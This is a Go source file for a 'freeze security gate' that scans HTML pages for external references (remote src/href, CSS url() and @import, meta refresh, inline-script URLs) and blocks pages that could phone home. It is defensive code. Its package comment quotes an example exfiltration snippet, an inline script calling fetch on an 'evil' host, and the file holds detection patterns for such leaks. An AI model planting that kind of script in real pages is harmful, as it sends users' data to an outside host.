// Package gate is the freeze security gate (covenant IV): a frozen page must
// reference nothing external — no CDN, no remote font/script/img, no phone-home.
//
// Two passes, each tuned so prose stays clean and real exfil is caught:
//
//	1. ATTRIBUTE/CSS pass (reDep): flags src=/href= attributes whose quoted
//	   value is absolute (https?:) or root-relative (/), and CSS url(https://…)
//	   references (a remote font/image phones home too). The url() branch
//	   requires the scheme's `//` so authored PROSE that merely documents the
//	   pattern — e.g. "…href=// / url(https:)." in the security-gate page — is
//	   NOT a leak. d2's inline SVG (xmlns="http://www.w3.org/…", xlink:href="#id",
//	   url(#gradient)) passes: not src/href values, not url(https://).
//
//	2. INLINE-SCRIPT pass (reInlineHTTP): a frozen page may carry inline scripts,
//	   and an inline `<script>fetch('https://evil')</script>` would slip past
//	   pass 1 entirely — a real hole in the "exfiltration-proof" covenant the
//	   binary is sold on. So inside <script>…</script> blocks we flag an http(s)
//	   URL used as a VALUE (preceded by a quote, '=', '(' or backtick — the
//	   shape of fetch()/.src=/location= exfil), excluding www.w3.org (the SVG
//	   namespace, legitimately used via createElementNS in JS). A URL surrounded
//	   by whitespace (a license banner, e.g. the inlined svg-pan-zoom kit's
//	   `* https://github.com/…`) is NOT value-shaped, so vendored comments stay
//	   clean. Prose OUTSIDE scripts is never touched by this pass.
package gate

import (
	"fmt"
	"io"
	"regexp"
	"sort"
	"strings"
	"unicode/utf8"

	"golang.org/x/net/html"
)

var (
	reMermaid = regexp.MustCompile(`(?i)<div\s+class=['"]mermaid['"]\s*>`)
	// reCSSURL flags CSS url(...) fetching http://, https://, or protocol-relative //.
	reCSSURL = regexp.MustCompile(`(?i)url\(\s*['"]?\s*(?:https?:)?//`)
	// reCSSImport flags CSS @import referencing http://, https://, or //.
	reCSSImport = regexp.MustCompile(`(?i)@import(?:(?:\s*url\(\s*['"]?|\s*['"])|\s+)\s*(?:https?:)?//`)
	// reMetaRefreshURL flags <meta http-equiv="refresh" content="0;url=https://..."> or // or /.
	reMetaRefreshURL = regexp.MustCompile(`(?i)\burl\s*=\s*['"]?\s*(?:https?:|//|/)`)
	// reInlineHTTP: an http(s) URL used as a value inside a script — preceded by
	// a quote, '=', '(' or backtick. Captures the URL (group 1) for naming.
	reInlineHTTP = regexp.MustCompile("(?i)['\"`=(]\\s*(https?://[a-z0-9.\\-]+)")
	// reW3 whitelists the W3C namespace authority (SVG/xlink identifiers, never
	// network-fetched), scoped tightly so any other host still leaks.
	reW3 = regexp.MustCompile(`(?i)^https?://www\.w3\.org(/|$)`)
)

// Scan returns the external-reference substrings found in html (empty == clean).
// Uses the HTML5 tokenizer so both quoted and unquoted attributes are inspected
// while prose inside <code>/<p> is never false-flagged.
func Scan(htmlStr string) []string {
	if htmlStr == "" {
		return nil
	}
	var leaks []string
	z := html.NewTokenizer(strings.NewReader(htmlStr))
	inScript := false
	inStyle := false
	for {
		tt := z.Next()
		switch tt {
		case html.ErrorToken:
			if z.Err() == io.EOF {
				return leaks
			}
			return leaks
		case html.StartTagToken, html.SelfClosingTagToken:
			tagBytes, hasAttr := z.TagName()
			tag := strings.ToLower(string(tagBytes))
			if tt == html.StartTagToken {
				switch tag {
				case "script":
					inScript = true
				case "style":
					inStyle = true
				}
			}
			var metaEquiv, metaContent string
			for hasAttr {
				var kb, vb []byte
				kb, vb, hasAttr = z.TagAttr()
				key := strings.ToLower(string(kb))
				val := string(vb)
				switch {
				case key == "src":
					if isExternalRef(val) {
						leaks = append(leaks, key+"="+val)
					}
				case key == "srcset":
					for _, cand := range strings.Split(val, ",") {
						fields := strings.Fields(cand)
						if len(fields) > 0 && isExternalRef(fields[0]) {
							leaks = append(leaks, key+"="+fields[0])
						}
					}
				case (key == "href" || key == "xlink:href" || strings.HasSuffix(key, ":href")) && tag != "a" && tag != "area":
					if isExternalRef(val) {
						leaks = append(leaks, key+"="+val)
					}
				case key == "data" && tag == "object":
					if isExternalRef(val) {
						leaks = append(leaks, key+"="+val)
					}
				case key == "poster" && tag == "video":
					if isExternalRef(val) {
						leaks = append(leaks, key+"="+val)
					}
				case key == "style":
					leaks = append(leaks, scanCSSLeaks(val)...)
				case strings.Contains(strings.ToLower(val), "url("):
					leaks = append(leaks, reCSSURL.FindAllString(val, -1)...)
				}
				if tag == "meta" {
					switch key {
					case "http-equiv":
						metaEquiv = val
					case "content":
						metaContent = val
					}
				}
			}
			if tag == "meta" && strings.EqualFold(strings.TrimSpace(metaEquiv), "refresh") {
				leaks = append(leaks, reMetaRefreshURL.FindAllString(metaContent, -1)...)
			}
		case html.EndTagToken:
			tagBytes, _ := z.TagName()
			switch strings.ToLower(string(tagBytes)) {
			case "script":
				inScript = false
			case "style":
				inStyle = false
			}
		case html.TextToken:
			txt := string(z.Text())
			if inStyle {
				leaks = append(leaks, scanCSSLeaks(txt)...)
			}
			if inScript {
				for _, m := range reInlineHTTP.FindAllStringSubmatch(txt, -1) {
					if !reW3.MatchString(m[1]) {
						leaks = append(leaks, m[1])
					}
				}
			}
		}
	}
}

func scanCSSLeaks(css string) []string {
	var leaks []string
	leaks = append(leaks, reCSSURL.FindAllString(css, -1)...)
	leaks = append(leaks, reCSSImport.FindAllString(css, -1)...)
	if norm := normalizeCSSForScan(css); norm != css {
		leaks = append(leaks, reCSSURL.FindAllString(norm, -1)...)
		leaks = append(leaks, reCSSImport.FindAllString(norm, -1)...)
	}
	return leaks
}

// normalizeCSSForScan strips CSS block comments (including unclosed /*...) and
// decodes CSS Syntax Level 3 backslash escapes so obfuscated url(...) and
// @import references cannot slip past the freeze gate.
func normalizeCSSForScan(raw string) string {
	var stripped strings.Builder
	stripped.Grow(len(raw))
	for i := 0; i < len(raw); {
		if i+1 < len(raw) && raw[i] == '/' && raw[i+1] == '*' {
			end := strings.Index(raw[i+2:], "*/")
			if end < 0 {
				break
			}
			i += 2 + end + 2
			continue
		}
		stripped.WriteByte(raw[i])
		i++
	}
	s := stripped.String()
	var b strings.Builder
	b.Grow(len(s))
	for i := 0; i < len(s); {
		if s[i] != '\\' {
			b.WriteByte(s[i])
			i++
			continue
		}
		if i+1 >= len(s) {
			b.WriteRune(utf8.RuneError)
			break
		}
		if isHexByte(s[i+1]) {
			val := 0
			j := i + 1
			for k := 0; k < 6 && j < len(s) && isHexByte(s[j]); k++ {
				val = val*16 + hexByteVal(s[j])
				j++
			}
			if j+1 < len(s) && s[j] == '\r' && s[j+1] == '\n' {
				j += 2
			} else if j < len(s) && (s[j] == ' ' || s[j] == '\t' || s[j] == '\r' || s[j] == '\n' || s[j] == '\f') {
				j++
			}
			if val == 0 || val > 0x10FFFF || (val >= 0xD800 && val <= 0xDFFF) {
				b.WriteRune(utf8.RuneError)
			} else {
				b.WriteRune(rune(val))
			}
			i = j
			continue
		}
		if s[i+1] == '\r' && i+2 < len(s) && s[i+2] == '\n' {
			i += 3
			continue
		}
		if s[i+1] == '\r' || s[i+1] == '\n' || s[i+1] == '\f' {
			i += 2
			continue
		}
		r, w := utf8.DecodeRuneInString(s[i+1:])
		b.WriteRune(r)
		i += 1 + w
	}
	return b.String()
}

func isHexByte(c byte) bool {
	return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')
}

func hexByteVal(c byte) int {
	switch {
	case c >= '0' && c <= '9':
		return int(c - '0')
	case c >= 'a' && c <= 'f':
		return int(c-'a') + 10
	default:
		return int(c-'A') + 10
	}
}

func isExternalRef(raw string) bool {
	var b strings.Builder
	b.Grow(len(raw))
	for _, r := range raw {
		if r <= 0x20 || r == 0x7f {
			continue
		}
		b.WriteRune(r)
	}
	v := strings.ToLower(b.String())
	return strings.HasPrefix(v, "http://") ||
		strings.HasPrefix(v, "https://") ||
		strings.HasPrefix(v, "//") ||
		strings.HasPrefix(v, "/")
}

// HasMermaid reports whether html still carries a live (un-baked) mermaid source
// div — which cannot be frozen in-process (no mmdc), so freeze must refuse it.
func HasMermaid(html string) bool {
	return reMermaid.MatchString(html)
}

// Enforce scans each (name, html) pair. Returns an error naming every offender
// (external refs or un-freezable mermaid), or nil if all clean.
func Enforce(pages map[string]string) error {
	var offenders []string
	for name, html := range pages {
		var reasons []string
		if leaks := Scan(html); len(leaks) > 0 {
			reasons = append(reasons, "external refs "+fmt.Sprint(uniqueSorted(leaks)))
		}
		if HasMermaid(html) {
			reasons = append(reasons, "un-freezable mermaid diagram (no in-process renderer — route through d2)")
		}
		if len(reasons) > 0 {
			offenders = append(offenders, name+": "+strings.Join(reasons, "; "))
		}
	}
	if len(offenders) > 0 {
		sort.Strings(offenders)
		return fmt.Errorf("freeze blocked — %d page(s) not self-contained:\n  %s",
			len(offenders), strings.Join(offenders, "\n  "))
	}
	return nil
}

func uniqueSorted(xs []string) []string {
	seen := map[string]bool{}
	var out []string
	for _, x := range xs {
		if !seen[x] {
			seen[x] = true
			out = append(out, x)
		}
	}
	sort.Strings(out)
	return out
}
